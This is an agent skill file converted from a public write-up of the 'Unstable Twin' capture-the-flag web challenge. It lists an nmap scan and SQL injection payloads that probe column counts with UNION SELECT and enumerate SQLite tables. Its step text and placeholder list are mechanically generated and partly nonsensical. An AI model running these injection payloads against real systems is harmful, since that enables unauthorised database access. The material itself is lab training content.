---
id: challenge-unstable-twin-5a9e1b
name: Unstable Twin
description: Public write-up for Unstable Twin.
category: web
triggers: [unstable twin, sql_injection, unknown, unstable, twin]
tools: [nmap, gobuster, curl, python, strings, file, steghide, john, cyberchef]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: slowdeb-tryhackme-345042fcd479
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Unstable Twin

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `slowdeb-tryhackme-345042fcd479.json` (`TECH-7987AA6A0BB5074C`)
**Source validation:** `imported`

## When to use

- Unstable Twin
- sql_injection
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -A -p- {target_ip} -oN nmap.txt -T4

-sV → Probe open ports to determine service
-sC → Scan using the default set of scripts
-p- → Scan all ports
-oN → Save the ouput of the scan in a file
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
1' UNION SELECT 1--+ '"
1' UNION SELECT 1,2--+ '"
1' UNION SELECT 1,2,3--+ '"
1' UNION SELECT 1,2,3,4--+ '"
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
payload = ["1' UNION SELECT 1, tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'--+ '"]
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
SELECT tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
SELECT 1, tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
1' UNION SELECT 1, tbl_name FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'--+ '
```

## Placeholders to review

`UNION`, `SELECT`, `FROM`, `WHERE`, `NOT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
